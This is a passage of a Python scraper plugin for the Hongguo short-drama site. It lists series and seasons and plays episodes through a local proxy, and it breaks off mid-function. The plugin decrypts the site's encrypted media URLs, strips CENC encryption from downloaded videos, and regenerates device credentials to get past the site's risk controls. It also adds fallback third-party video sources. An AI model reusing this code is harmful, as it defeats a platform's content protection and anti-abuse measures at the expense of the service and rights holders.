    if _HG_SEASON_RE.search(raw) or _HG_TAIL_RE.search(raw):
        return ""
    mn = _HG_MAIN_TAIL_RE.sub("", main).strip("：:·-—_ 　")
    if mn == main and re.search(r"[0-9]", main[-2:]):
        return ""
    return mn


def _hg_probe_kws(base: str, n: int, name: str) -> list:
    if _HG_TAIL_SEASON_RE.search(name or ""):
        kws = [base + _hg_cn(n) + "季", base + "第" + _hg_cn(n) + "季"]
        return ([base] if n == 1 else []) + kws
    mn = _hg_main_style(name)
    if mn:
        _main, sub = _hg_split_title(name)
        if _HG_MAIN_TAIL_RE.search(_main):
            return []
        return [mn + str(n) + "：" + sub]
    if _hg_bare_style(name):
        kws = [base + "第%s季" % _hg_cn(n), base + str(n)]
        return ([base] if n == 1 else []) + kws
    kws = [base + "第%s季" % _hg_cn(n)]
    return ([base] if n == 1 else []) + kws


def _hg_base_name(name: str) -> str:
    raw = str(name or "").strip()
    b = _HG_SEASON_RE.sub("", raw).strip("：:·-—_ 　")
    if b == raw:
        b2 = _HG_TAIL_RE.sub("", raw).strip("：:·-—_ 　")
        if len(b2) >= 4 and b2 != raw:
            b = b2
    if b == raw:
        b3 = _HG_TAIL_SEASON_RE.sub("", raw).strip("：:·-—_ 　")
        if len(b3) >= 4 and b3 != raw:
            b = b3
    if len(b) < 4:
        return ""
    return b


def _hg_group_id(sd: Any) -> str:
    si = sd.get("season_info") if isinstance(sd, Mapping) else None
    if isinstance(si, Mapping) and si.get("series_group_id"):
        return str(si["series_group_id"])
    return ""


def _hg_series_detail(sid: str, timeout: float = 7.0, attempts: int = 1) -> dict | None:
    try:
        payload = _data(SITE + "/detail?series_id=" + quote(str(sid), safe=""),
                        timeout=timeout, attempts=attempts)
        page = ((payload.get("loaderData") or {}).get("detail_page") or {})
        s = page.get("seriesDetail") or {}
        if isinstance(s, Mapping) and s.get("vid_list"):
            return dict(s)
    except Exception:
        pass
    return None


# 2026-12-27 站点改版: detail 的 vid_list 变成 v1_... 令牌(且只剩可看的几集),
# 数字分集 id 在播放页 SSR 的 accessibleEpisodeTargets 映射里(令牌 -> 数字 id)。
_HG_VID_MAP: dict = {}


def _hg_resolve_vids(sid: str, vids: Any) -> list:
    """把 v1_ 令牌型分集 id 换回数字 id(取流接口只认数字 id); 数字原样保留。"""
    need = [str(v) for v in (vids or []) if str(v)]
    if not need or all(v.isdigit() for v in need):
        return need
    sid_s = str(sid or "")
    mapping = {}
    hit = _HG_VID_MAP.get(sid_s)
    if hit and time.time() - hit[0] < 600:
        mapping = hit[1]
    if not mapping:
        try:
            payload = _data(SITE + "/player/" + quote(sid_s, safe=""), timeout=8, attempts=1)
            for val in (payload.get("loaderData") or {}).values():
                if isinstance(val, Mapping) and isinstance(val.get("accessibleEpisodeTargets"), Mapping):
                    mapping = {str(k): str(v) for k, v in val["accessibleEpisodeTargets"].items()
                               if str(v).isdigit()}
                    break
        except Exception:
            mapping = {}
        if mapping:
            _HG_VID_MAP[sid_s] = (time.time(), mapping)
    out = []
    for v in need:
        if v.isdigit():
            out.append(v)
        elif v in mapping:
            out.append(mapping[v])
        else:
            out.append(v)
    return out


def _hg_probe_first(keywords: list, season_no: int, base: str = "") -> str:
    for kw in keywords:
        try:
            rows = _suggest_rows(kw, 10)
        except Exception:
            rows = []
        for r in rows or []:
            title = str(r.get("series_title") or "")
            hit = _hg_season_no(title) == season_no
            if not hit and season_no == 1 and base:
                # 第一季在站上通常就叫基名本身, 标题里没有「第一季」
                hit = (_hg_season_no(title) == 0 and _hg_base_name(title) == base)
            if hit:
                sid = str(r.get("series_id") or "")
                if sid:
                    return sid
    return ""


def _hg_seasons(sid: str, sd: Mapping, budget: float = 8.0) -> list:
    """同组各季 [(季号, seriesDetail)]; 找不到兄弟季时返回 [(0, sd)]。"""
    ck = "season:" + str(sid)
    hit = _HG_SEASON_CACHE.get(ck)
    if hit and time.time() - hit[0] < _HG_SEASON_TTL:
        return hit[1]
    sid = str(sid)
    nm = str(sd.get("series_name") or "")
    base = _hg_base_name(nm)
    gid = _hg_group_id(sd)
    if not base:
        return [(0, sd)]
    if not gid and _hg_season_no(nm) < 1 and not _hg_main_style(nm):
        # 没组号、标题也没季号线索: 只靠搜索猜会把番外篇并进来, 保持单季
        return [(0, sd)]
    deadline = time.time() + budget

    def _same_group(d: Mapping) -> bool:
        if not isinstance(d, Mapping):
            return False
        if str(d.get("series_id") or "") == sid:
            return True
        g = _hg_group_id(d)
        if gid and g:
            return g == gid
        b = _hg_base_name(str(d.get("series_name") or ""))
        if not b or b != base:
            return False
        if gid or g:
            return True
        return _hg_season_no(str(d.get("series_name") or "")) >= 1

    known: dict[int, str] = {}
    n0 = _hg_season_no(nm)
    known[n0 or 1] = sid
    try:
        for r in _suggest_rows(base, 20) or []:
            cid = str(r.get("series_id") or "")
            cnm = str(r.get("series_title") or "")
            if not cid or cid == sid or _hg_base_name(cnm) != base:
                continue
            n = _hg_season_no(cnm)
            if not n and _hg_main_style(nm) and _hg_main_style(cnm) == _hg_main_style(nm):
                n = 1
            if not n and n0 >= 2 and _hg_base_name(cnm) == base:
                # 从第二季及以后点进来时, 站上"第一季"就是不带季号的基名本身
                n = 1
            if n and n not in known:
                known[n] = cid
    except Exception:
        pass
    mx = max(known) if known else 1
    need = [x for x in range(1, mx + 2) if x not in known][:3]
    if need and time.time() < deadline - 0.5:
        try:
            with concurrent.futures.ThreadPoolExecutor(max_workers=len(need)) as ex:
                futs = {ex.submit(_hg_probe_first, _hg_probe_kws(base, n, nm), n, base): n
                        for n in need}
                for f, n in futs.items():
                    try:
                        cid = f.result(timeout=max(0.5, deadline - time.time()))
                    except Exception:
                        cid = ""
                    if cid and n not in known:
                        known[n] = cid
        except Exception:
            pass
    found = {sid: sd}
    jobs = {cid: n for n, cid in known.items() if cid and cid != sid}
    if jobs:
        try:
            with concurrent.futures.ThreadPoolExecutor(max_workers=min(8, len(jobs))) as ex:
                futs = {ex.submit(_hg_series_detail, cid): (n, cid) for cid, n in jobs.items()}
                done, _ = concurrent.futures.wait(
                    list(futs), timeout=max(1.0, deadline - time.time()),
                    return_when=concurrent.futures.ALL_COMPLETED)
                for f in done:
                    _n, cid = futs[f]
                    try:
                        d = f.result(timeout=0.1)
                    except Exception:
                        d = None
                    if d and _same_group(d):
                        found[cid] = d
        except Exception:
            pass
    seasons = []
    seen_v = set()
    self_v = set(str(v) for v in (sd.get("vid_list") or []))
    for cid, d in found.items():
        if not d or (cid != sid and not _same_group(d)):
            continue
        vids = [str(v) for v in (d.get("vid_list") or []) if str(v).isdigit()]
        if not vids:
            continue
        vset = set(vids)
        if cid != sid and self_v:
            small = min(len(vset), len(self_v))
            if small and len(vset & self_v) >= max(1, int(small * 0.5)):
                continue  # 同一部剧的重复条目
        key = tuple(vids)
        if key in seen_v:
            continue
        seen_v.add(key)
        seasons.append((_hg_season_no(str(d.get("series_name") or "")), d))
    if len(seasons) < 2:
        seasons = [(0, sd)]
    seasons.sort(key=lambda t: t[0] or 1)
    _HG_SEASON_CACHE[ck] = (time.time(), seasons)
    return seasons


class Spider(_BaseSpider):
    def __init__(self):
        # 设备凭证走本地持久化: 首次生成后落盘复用, 不再每次随机更换
        creds = _hg_device_creds()
        self.devid = creds[_DID_KEY]
        self.install_id = creds["install_id"]

    def getName(self):
        return "红果"

    def isVideoFormat(self, url):
        u = str(url or "").lower()
        return (".mp4" in u) or ("video_mp4" in u) or ("m3u8" in u) or ("mime_type=video" in u) or ("qznovelvod" in u)

    def manualVideoCheck(self):
        return False

    def getDependence(self):
        return []

    def download(self, path, url):
        return ""

    def liveContent(self, *args, **kwargs):
        return {}

    def isVPAYard(self, flag):
        return False

    def action(self, action):
        return ""

    def init(self, extend=""):
        # 设备凭证持久化在缓存目录(hg_device.json), 实例间共享; 不依赖用户私有配置。
        try:
            _hg_cache_cleanup(False)
        except Exception:
            pass
        return None

    def destroy(self):
        try:
            _hg_cache_cleanup(False)
        except Exception:
            pass

    def homeContent(self, filter):
        class_list = [
            {"type_id": "rank", "type_name": "热播榜单"},
            {"type_id": "all", "type_name": "真人短剧"},
            {"type_id": "comic", "type_name": "漫剧"},
            {"type_id": "ai_comic", "type_name": "AI剧"},
        ]
        # 首页列表 + 三套筛选表同一个线程池并发拉取; 命中磁盘缓存时直接返回, 启动不再等网络。
        results = {}
        try:
            with concurrent.futures.ThreadPoolExecutor(max_workers=4) as pool:
                futures = {"home": pool.submit(_home_page_list)}
                for ct in _CATEGORY_TYPE.values():
                    futures[ct] = pool.submit(_selector_items, ct)
                for name, future in futures.items():
                    try:
                        results[name] = future.result()
                    except Exception:
                        results[name] = None
        except Exception:
            results = {}
        filter_dict = {}
        for c in class_list:
            tid = c["type_id"]
            if tid == "rank":
                filter_dict[tid] = [_filter_group(
                    "rank", "榜单",
                    [(label, key) for key, (_, label) in _RANK_TYPE.items()])]
                continue
            ct = _CATEGORY_TYPE.get(tid, "real-drama")
            filter_dict[tid] = [_filter_group("cat", "类型",
                                              [("全部", "")] + (results.get(ct)
                                                                or _SELECTOR_FALLBACK.get(ct, [])))]
        home_list = results.get("home") or []
        return {"class": class_list, "filters": filter_dict, "list": home_list[:40]}
    def homeVideoContent(self):
        try:
            return {"list": _home_page_list()[:60]}
        except Exception:
            return {"list": []}
    def homeVod(self):
        # 部分宿主(TVBox/影视仓分支)读首页卡片走 homeVod 而不是 homeVideoContent
        try:
            return self.homeVideoContent()
        except Exception:
            return {"list": []}

    def _query(self, pg, q=None):
        try:
            pg = max(1, int(pg))
        except (TypeError, ValueError):
            pg = 1
        if q is None:
            q = {"tab": "1", "sort_type": "1"}
        return _category_loader(pg, q)
    def categoryContent(self, tid, pg, filter, extend):
        try:
            page = max(1, int(pg))
        except (TypeError, ValueError):
            page = 1
        if isinstance(extend, str) and extend:
            try:
                extend = json.loads(extend)
            except Exception:
                extend = {}
        sel = ""
        if isinstance(extend, dict):
            sel = str(extend.get("cat") or "").strip()
        if tid == "rank":
            # 榜单: 空页(含被 CDN 空壳挡掉的末页)时 pagecount 收敛为当前页, 防止播放器空转翻页
            rk = ""
            if isinstance(extend, dict):
                rk = str(extend.get("rank") or "").strip()
            p = _rank_loader(rk or "all", page)
            rows = p.get("rankList") or []
            if not rows:
                return {"page": page, "pagecount": page, "limit": 0, "total": 0, "list": []}
            pg = p.get("pagination") or {}
            total_pages = int(pg.get("totalPages") or 0)
            return {
                "page": page,
                "pagecount": total_pages if total_pages >= page else page + 1,
                "limit": len(rows),
                "total": total_pages * len(rows) if total_pages else len(rows),
                "list": [_rank_item(x) for x in rows],
            }
        # 官网现存的筛选维度只有路径式"全部分类": /category/<contentType>/<selector>
        base = "/category/" + _CATEGORY_TYPE.get(tid, "real-drama")
        for path in ([base + "/" + sel] if sel and sel not in ("all", "0") else []) + [base]:
            try:
                p = _category_loader(page, {}, path=path)
                rows = p.get("recommendList") or []
                if rows:
                    page_data = p.get("pagination") or {}
                    return {
                        "page": page,
                        "pagecount": int(page_data.get("totalPages") or 1),
                        "limit": len(rows),
                        "total": int(page_data.get("total") or len(rows)),
                        "list": [_cat_item(x) for x in rows],
                    }
            except Exception:
                pass
        return {"page": page, "pagecount": page, "limit": 0, "total": 0, "list": []}
    def searchContent(self, key, quick=False, pg="1"):
        try:
            page = max(1, int(pg))
        except (TypeError, ValueError):
            page = 1
        key = str(key or "").strip() or "短剧"
        p = _search_loader(key)
        rows = p.get("searchList") or []
        # 联想接口一次给全, 搜索只有一页; pagecount 固定 1, 免得壳反复翻空页拖慢搜索
        return {
            "page": page,
            "pagecount": 1,
            "limit": len(rows),
            "total": int(p.get("totalCount") or len(rows) or 0),
            "list": [_item(x) for x in rows],
        }


    def detailContent(self, ids):
        sid = str(ids[0] if isinstance(ids, (list, tuple)) else ids)
        sid = sid.replace("hg-series-v1:", "")
        # 详情页偶发 20s 以上才回: 10s 两次封顶, 不让"点开一部剧"卡到 1 分钟。
        p = ((_data(SITE + "/detail?series_id=" + quote(sid, safe=""), timeout=10, attempts=2).get("loaderData") or {}).get("detail_page") or {})
        s = p.get("seriesDetail") or {}
        vids = _hg_resolve_vids(sid, s.get("vid_list") or [])
        actors = [str(x.get("nickname")) for x in (s.get("celebrities") or []) if isinstance(x, dict) and x.get("nickname")]
        play_from = []
        play_url = []
        seasons = [(0, s)]
        try:
            seasons = _hg_seasons(sid, s)
        except Exception:
            seasons = [(0, s)]
        if len(seasons) > 1:
            # 多季: 季和画质两个维度都保留 —— 每季五档画质各一条线路,
            # 当前点进来的这季排最前; 「全季连播」放最后, 同样是五档画质。
            # 线路名统一用「季·画质」两段式(如「第一季·红果超清」),
            # 客户端据此把「播放源」只显示画质、另起一行「多季」显示季。
            seq = sorted(seasons, key=lambda t: t[0] or 1)
            cur = str(sid)
            groups = []
            used = set()
            for i, (no, d) in enumerate(seq, 1):
                evids = [v for v in _hg_resolve_vids(str(d.get("series_id") or ""),
                                                    d.get("vid_list") or [])
                         if str(v).isdigit()]
                if not evids or tuple(evids) in used:
                    continue
                used.add(tuple(evids))
                groups.append((str(d.get("series_id") or ""),
                               "第%s季" % _hg_cn(no or i), evids))
            ordered = ([g for g in groups if g[0] == cur]
                       + [g for g in groups if g[0] != cur])
            for _gid, label, evids in ordered:
                for q, line_name in _HG_QUALITY_LINES:
                    play_from.append("%s·%s" % (label, line_name))
                    play_url.append("#".join(
                        "%s 第%d集$%s%s:%s" % (label, i + 1, EPISODE_PREFIX, q, v)
                        for i, v in enumerate(evids)
                    ))
            if len(groups) > 1:
                all_eps = []
                seen_all = set()
                for _gid, label, evids in groups:
                    for i, v in enumerate(evids):
                        if v in seen_all:
                            continue
                        seen_all.add(v)
                        all_eps.append(("%s 第%d集" % (label, i + 1), v))
                for q, line_name in _HG_QUALITY_LINES:
                    play_from.append("全季连播·%s" % line_name)
                    play_url.append("#".join(
                        "%s$%s%s:%s" % (nm, EPISODE_PREFIX, q, v) for nm, v in all_eps
                    ))
        if not play_from:
            # 单季: 沿用五档画质线路, 原样不动
            for q, line_name in _HG_QUALITY_LINES:
                eps = "#".join(
                    "第%d集%s%s%s%s" % (i + 1, "$", EPISODE_PREFIX, q + ":", str(v))
                    for i, v in enumerate(vids)
                )
                play_from.append(line_name)
                play_url.append(eps)
        return {"list": [{"vod_id": sid, "vod_name": str(s.get("series_name") or ""), "vod_pic": str(s.get("series_cover") or ""), "vod_year": "", "vod_area": "", "vod_director": "", "vod_actor": ",".join(actors), "vod_content": str(s.get("series_intro") or ""), "vod_remarks": str(s.get("episode_right_text") or ""), "vod_play_from": "$$$".join(play_from), "vod_play_url": "$$$".join(play_url)}]}
    def playerContent(self, flag, id, vipFlags=None):
        # 从线路名（flag，如“红果超清/红果高清”）与集 token 双路解析清晰度。
        # token 已是 'hg-episode-v1:<q>:<vid>'，flag 用于旧壳只传线路名时兜底。
        token_q, vid = _split_episode_token(id)
        line_q = "1080"
        for name_key, candidate_q in _QUALITY_LINE_NAME_TO_Q.items():
            if name_key in str(flag or ""):
                line_q = candidate_q
                break
        q = line_q if token_q == "1080" and str(flag) else token_q
        q = q if q in _QUALITY_LINE_NAME_TO_Q else "1080"
        if not str(vid).isdigit():
            return {
                "parse": 1,
                "jx": 0,
                "playUrl": "",
                "url": SITE + "/",
                "header": {"User-Agent": UA},
            }
        # 两条播放链路：
        # 1) 壳代理(localProxy)：必须整集下载+解密完才吐首字节，集大/CDN 慢时播放器直接判
        #    "Failed to open"，用户重开同一集时才命中缓存立刻能播 —— 这就是偶发加载错误的根因；
        # 2) 本机 Range 流：只拉 moov(~几十 KB) 就出首帧，边播边解 CENC，不再撞播放器超时。
        # 有原生 AES 时优先 2)（1MB 分片解密是毫秒级）；纯 Python AES 太慢，仍走 1) 靠缓存。
        proxy = ""
        try:
            if hasattr(self, "getProxyUrl"):
                proxy = (self.getProxyUrl() or "").strip()
        except Exception:
            proxy = ""

        params = {
            "vid": vid,
            "q": q,
            "did": self.devid or "",
            "iid": self.install_id or "",
        }

        def _stream_result():
            port = 0
            try:
                port = _start_stream_server()
            except Exception:
                port = 0
            if not port:
                return None
            # 立刻后台预建会话, 播放器发第一条 Range 时通常已就绪, 不再偶发"加载失败"
            _prefetch_stream(vid, q, {_DID_KEY: params["did"],
                                      "install_id": params["iid"]})
            return {
                "parse": 0,
                "jx": 0,
                "playUrl": "",
                "url": "http://127.0.0.1:%d/hg.mp4?%s" % (port, urlencode(params)),
                "header": {"User-Agent": UA},
            }

        def _proxy_result():
            if not proxy:
                return None
            sep = "&" if "?" in proxy else "?"
            # 壳代理路径也要整集下载+解密: 提前在后台跑, 壳真来取时直接命中磁盘缓存
            def _prefetch_proxy():
                def run():
                    try:
                        self.localProxy(dict(params, hg="cenc"))
                    except Exception:
                        pass
                try:
                    threading.Thread(target=run, daemon=True).start()
                except Exception:
                    pass
            _prefetch_proxy()
            # 保留壳自带的 do=py，只追加业务参数与清晰度线路
            return {
                "parse": 0,
                "jx": 0,
                "playUrl": "",
                "url": proxy + sep + urlencode(dict(params, hg="cenc")),
                "header": {
                    "User-Agent": MEDIA_UA,
                },
            }

        builders = (_stream_result, _proxy_result) if (
            PREFER_LOCAL_STREAM and _aes_is_fast()
        ) else (_proxy_result, _stream_result)
        for build in builders:
            result = build()
            if result:
                return result
        return {
            "parse": 1,
            "jx": 0,
            "playUrl": "",
            "url": SITE + "/",
            "header": {"User-Agent": UA},
        }


    def proxy(self, param):
        """部分壳调用 proxy 而不是 localProxy。"""
        return self.localProxy(param)

    def localProxy(self, param):
        """壳本地代理入口: 同一集串行化, 播放器请求能直接复用预取线程的下载结果。"""
        # 网盘线路(久久/新短剧)的本地代理请求带 url/header/Range, 交给网盘分片代理
        if isinstance(param, dict) and (param.get("url") or param.get("URL")):
            try:
                return mt_proxy_handle(param)
            except Exception:
                pass
        param = param or {}
        vid = str(
            param.get("vid")
            or param.get("id")
            or param.get("mediaId")
            or ""
        ).strip()
        q = str(param.get("q") or param.get("quality") or "").strip()
        if not vid or not vid.isdigit():
            return self._local_proxy_impl(param)
        with _episode_lock(vid, q):
            return self._local_proxy_impl(param)

    def _local_proxy_impl(self, param):
        """壳本地代理：优先读缓存；无原生 AES 时避免一上来就解 1080 整集导致超时失败。"""
        import traceback
        param = param or {}
        vid = str(
            param.get("vid")
            or param.get("id")
            or param.get("mediaId")
            or ""
        ).strip()
        if not vid or not str(vid).isdigit():
            for _key, value in param.items():
                text = str(value or "").strip()
                if text.isdigit() and len(text) >= 10:
                    vid = text
                    break
        if not vid:
            return [400, "text/plain; charset=utf-8", b"missing vid"]

        try:
            cfg = {
                _DID_KEY: str(param.get("did") or self.devid or ""),
                "install_id": str(param.get("iid") or self.install_id or ""),
            }
            user_q = str(param.get("q") or param.get("quality") or "").strip()
            # 有原生 AES：优先 1080；纯 Python AES 很慢：先 720 保证能播，再尝试更高
            if user_q:
                order = [user_q, "1080", "720", "480", "360"]
            elif _aes_is_fast():
                order = ["1080", "720", "480", "360"]
            else:
                order = ["720", "480", "1080", "360"]
            # dedupe
            seen_q = set()
            quals = []
            for q in order:
                if q and q not in seen_q:
                    seen_q.add(q)
                    quals.append(q)

            # 缓存命中直接返回。用户指定线路清晰度(user_q)时，只认该清晰度缓存，
            # 不能回退命中其它清晰度缓存（否则请求480会拿到360内容）。
            if user_q:
                primary = [user_q]
            else:
                primary = quals
            for q in primary:
                cached = _hg_cache_get(vid, q)
                # 旧版本可能缓存过 bvc2 私有编码的集，播放器解不了，当作未命中重取。
                if cached and _mp4_playable(cached):
                    return [200, "video/mp4", cached]

            last_err = None
            # 整条链路最多跑两轮：第二轮换新设备凭证重取模型，规避偶发风控/CDN 抖动，
            # 让播放器第一次请求就自愈，省掉"点几下才能播"的手动重试。
            for round_index in range(2):
                if round_index:
                    try:
                        auto = _hg_device_reset()
                        cfg = {
                            _DID_KEY: auto[_DID_KEY],
                            "install_id": auto["install_id"],
                        }
                    except Exception:
                        pass
                try:
                    model = _video_model(vid, cfg)
                    rows = _video_list_from_model(model)
                except Exception as model_err:
                    last_err = "video_model round=%d err=%s" % (round_index, model_err)
                    continue
                if not rows:
                    last_err = "empty video list round=%d" % round_index
                    continue

                for wanted in quals:
                    try:
                        # 再查一次该清晰度缓存（model 解析后）
                        cached = _hg_cache_get(vid, wanted)
                        if cached and _mp4_playable(cached):
                            return [200, "video/mp4", cached]

                        _, item = _select_quality(rows, wanted)
                        url = _media_url(item)
                        spade = _spade_value(item)
                        if not url:
                            last_err = "missing url q=%s" % wanted
                            continue
                        try:
                            key_seed = _key_seed_from_model(model)
                            if key_seed:
                                url = _decrypt_spade_url(url, key_seed)
                        except Exception:
                            pass

                        # 先只拉 moov 看视频编码：bvc2 这类私有编码播放器解不了，
                        # 提前换下一个清晰度，避免整集下载完才发现播不了。
                        try:
                            _, _, probe_moov = _fetch_moov(url)
                        except Exception as probe_err:
                            last_err = "moov probe failed q=%s err=%s" % (wanted, probe_err)
                            continue
                        if not _moov_playable(probe_moov):
                            last_err = "undecodable codec q=%s %s" % (
                                wanted, b",".join(sorted(_moov_video_codecs(probe_moov)))
                            )
                            continue

                        # 下载超时：纯 AES 环境更短，避免壳端空等后失败
                        dl_timeout = 150 if _aes_is_fast() else 90
                        # 不带 Referer: 部分 CDN 节点带 Referer 会 403(见 MEDIA_HEADERS 注释)
                        media_headers = {"User-Agent": MEDIA_UA}
                        try:
                            body = _multi_download(
                                url,
                                headers=media_headers,
                                timeout=dl_timeout,
                                workers=4 if _aes_is_fast() else 3,
                            )
                        except Exception as dl_err:
                            last_err = "download failed q=%s err=%s" % (wanted, dl_err)
                            continue
                        if not body:
                            last_err = "empty body q=%s" % wanted
                            continue

                        # 纯 AES 且体积过大时跳过超大 1080，减少必超时
                        if (not _aes_is_fast()) and wanted in ("1080", "4k") and len(body) > 45 * 1024 * 1024:
                            last_err = "skip large %s without native AES size=%s" % (wanted, len(body))
                            continue

                        encrypted = b"encv" in body or b"enca" in body
                        if encrypted and not spade:
                            last_err = "encrypted without spade q=%s" % wanted
                            continue
                        plain = decrypt_mp4_cenc(body, derive_content_key(spade)) if encrypted else body
                        if len(plain) < 64 or (b"ftyp" not in plain[:64] and b"moov" not in plain[:4096]):
                            last_err = "bad mp4 after decrypt q=%s" % wanted
                            continue
                        if not _mp4_playable(plain):
                            last_err = "undecodable codec after decrypt q=%s" % wanted
                            continue
                        try:
                            _hg_cache_put(vid, wanted, plain)
                        except Exception:
                            pass
                        return [200, "video/mp4", plain]
                    except Exception as one_err:
                        last_err = "%s q=%s" % (one_err, wanted)
                        continue

            msg = "hg localProxy failed: %s" % last_err
            return [500, "text/plain; charset=utf-8", msg.encode("utf-8")]
        except Exception as exc:
            msg = "hg localProxy failed: %s\n%s" % (exc, traceback.format_exc())
            return [500, "text/plain; charset=utf-8", msg.encode("utf-8")]


# ============================================================================
# 合并版重建（2026-11-24 第二轮修复）
#   取流基座：红果v1.1.4.py（当日唯一实测可出流的链路：preload 形态）
#   回移模块：红果短剧_合并版.py 尾块（多源线路 / 六分类与筛选 / 帳號歷史 / 推荐流 / 相关短剧）
#   叠加：红果显季-修复版.py 的分季修复（含依赖闭包）、红果(2)/显季 的 v5 取流栈（末端备用）
#   弹幕：基座本身无弹幕功能，保持关闭
# ============================================================================

# ---- 基座缺失的标准库导入（多源模块需要）----
import ssl
import urllib.request
import urllib.parse


def text(v):
    if v is None:
        return ""
    return str(v).strip()


# --- AES-128 (FIPS-197)，用于 ttEncrypt 的 CBC-Pkcs7

_AES_SBOX = (
    0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7, 0xab, 0x76,
    0xca, 0x82, 0xc9, 0x7d, 0xfa, 0x59, 0x47, 0xf0, 0xad, 0xd4, 0xa2, 0xaf, 0x9c, 0xa4, 0x72, 0xc0,
    0xb7, 0xfd, 0x93, 0x26, 0x36, 0x3f, 0xf7, 0xcc, 0x34, 0xa5, 0xe5, 0xf1, 0x71, 0xd8, 0x31, 0x15,
    0x04, 0xc7, 0x23, 0xc3, 0x18, 0x96, 0x05, 0x9a, 0x07, 0x12, 0x80, 0xe2, 0xeb, 0x27, 0xb2, 0x75,
    0x09, 0x83, 0x2c, 0x1a, 0x1b, 0x6e, 0x5a, 0xa0, 0x52, 0x3b, 0xd6, 0xb3, 0x29, 0xe3, 0x2f, 0x84,
    0x53, 0xd1, 0x00, 0xed, 0x20, 0xfc, 0xb1, 0x5b, 0x6a, 0xcb, 0xbe, 0x39, 0x4a, 0x4c, 0x58, 0xcf,
    0xd0, 0xef, 0xaa, 0xfb, 0x43, 0x4d, 0x33, 0x85, 0x45, 0xf9, 0x02, 0x7f, 0x50, 0x3c, 0x9f, 0xa8,
    0x51, 0xa3, 0x40, 0x8f, 0x92, 0x9d, 0x38, 0xf5, 0xbc, 0xb6, 0xda, 0x21, 0x10, 0xff, 0xf3, 0xd2,
    0xcd, 0x0c, 0x13, 0xec, 0x5f, 0x97, 0x44, 0x17, 0xc4, 0xa7, 0x7e, 0x3d, 0x64, 0x5d, 0x19, 0x73,
    0x60, 0x81, 0x4f, 0xdc, 0x22, 0x2a, 0x90, 0x88, 0x46, 0xee, 0xb8, 0x14, 0xde, 0x5e, 0x0b, 0xdb,
    0xe0, 0x32, 0x3a, 0x0a, 0x49, 0x06, 0x24, 0x5c, 0xc2, 0xd3, 0xac, 0x62, 0x91, 0x95, 0xe4, 0x79,
    0xe7, 0xc8, 0x37, 0x6d, 0x8d, 0xd5, 0x4e, 0xa9, 0x6c, 0x56, 0xf4, 0xea, 0x65, 0x7a, 0xae, 0x08,
    0xba, 0x78, 0x25, 0x2e, 0x1c, 0xa6, 0xb4, 0xc6, 0xe8, 0xdd, 0x74, 0x1f, 0x4b, 0xbd, 0x8b, 0x8a,
    0x70, 0x3e, 0xb5, 0x66, 0x48, 0x03, 0xf6, 0x0e, 0x61, 0x35, 0x57, 0xb9, 0x86, 0xc1, 0x1d, 0x9e,
    0xe1, 0xf8, 0x98, 0x11, 0x69, 0xd9, 0x8e, 0x94, 0x9b, 0x1e, 0x87, 0xe9, 0xce, 0x55, 0x28, 0xdf,
    0x8c, 0xa1, 0x89, 0x0d, 0xbf, 0xe6, 0x42, 0x68, 0x41, 0x99, 0x2d, 0x0f, 0xb0, 0x54, 0xbb, 0x16,
)

_AES_RCON = (0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36)


def _aes_xtime(a):
    a <<= 1
    if a & 0x100:
        a ^= 0x11B
    return a & 255


def _aes_mul(a, b):
    r = 0
    while b:
        if b & 1:
            r ^= a
        a = _aes_xtime(a)
        b >>= 1
    return r


def _aes_expand_key(key):
    w = [list(key[i * 4:i * 4 + 4]) for i in range(4)]
    for i in range(4, 44):
        t = list(w[i - 1])
        if i % 4 == 0:
            t = t[1:] + t[:1]
            t = [_AES_SBOX[x] for x in t]
            t[0] ^= _AES_RCON[i // 4 - 1]
        w.append([w[i - 4][j] ^ t[j] for j in range(4)])
    return w


def _aes_encrypt_block(block, w):
    s = list(block)
    for c in range(4):
        for r in range(4):
            s[4 * c + r] ^= w[c][r]
    for rnd in range(1, 11):
        s = [_AES_SBOX[x] for x in s]
        old = list(s)
        for r in range(1, 4):
            for c in range(4):
                s[4 * c + r] = old[4 * ((c + r) % 4) + r]
        if rnd != 10:
            for c in range(4):
                a0, a1, a2, a3 = s[4 * c], s[4 * c + 1], s[4 * c + 2], s[4 * c + 3]
                s[4 * c] = _aes_mul(a0, 2) ^ _aes_mul(a1, 3) ^ a2 ^ a3
                s[4 * c + 1] = a0 ^ _aes_mul(a1, 2) ^ _aes_mul(a2, 3) ^ a3
                s[4 * c + 2] = a0 ^ a1 ^ _aes_mul(a2, 2) ^ _aes_mul(a3, 3)
                s[4 * c + 3] = _aes_mul(a0, 3) ^ a1 ^ a2 ^ _aes_mul(a3, 2)
        for c in range(4):
            for r in range(4):
                s[4 * c + r] ^= w[rnd * 4 + c][r]
    return bytes(s)


def _aes_cbc_encrypt_pkcs7(data, key, iv):
    data = bytes(data)
    pad = 16 - len(data) % 16
    data = data + bytes([pad]) * pad
    w = _aes_expand_key(bytes(key))
    prev = bytes(iv)
    out = bytearray()
    for i in range(0, len(data), 16):
        blk = bytes(a ^ b for a, b in zip(data[i:i + 16], prev))
        prev = _aes_encrypt_block(blk, w)
        out += prev
    return bytes(out)


# --- 備用播放源（紅果取流被網關封鎖時的兜底） ---

_BACKUP_SOURCES = (
    ("360", "https://360zy.com/api.php/provide/vod/"),
    ("liangzi", "https://cj.lziapi.com/api.php/provide/vod/"),
    ("ffzy", "https://cj.ffzyapi.com/api.php/provide/vod/"),
    ("dytt", "https://caiji.dyttzyapi.com/api.php/provide/vod/"),
)


def _backup_norm(s):
    t = re.sub(r"\s+", "", text(s))
    t = re.sub(r"[（(].*?[）)]", "", t)
    t = re.sub(r"[：:，,。！!？?·\-—_]", "", t)
    for w in ("短剧", "合集", "全集", "第.季", "第.部", "第.集"):
        t = re.sub(w, "", t)
    return t


def _precise_norm(s):
    """相關短劇用的精準歸一化：只去空白/標點/括號，保留「第X季/第X部」，避免跨季誤配。"""
    t = re.sub(r"\s+", "", text(s))
    t = re.sub(r"[（(].*?[）)]", "", t)
    t = re.sub(r"[：:，,。！!？?·\-—_、]", "", t)
    for w in ("短剧", "合集", "全集"):
        t = re.sub(w, "", t)
    return t


def _backup_aliases(name):
    out = []
    raw = text(name)
    if raw:
        out.append(raw)
    for sep in ("之", "，", "：", ":"):
        if sep in raw:
            head = text(raw.split(sep)[0])
            if len(head) >= 3:
                out.append(head)
    seen, res = set(), []
    for x in out:
        if x and x not in seen:
            seen.add(x)
            res.append(x)
    return res


def _backup_episodes(v):
    best = []
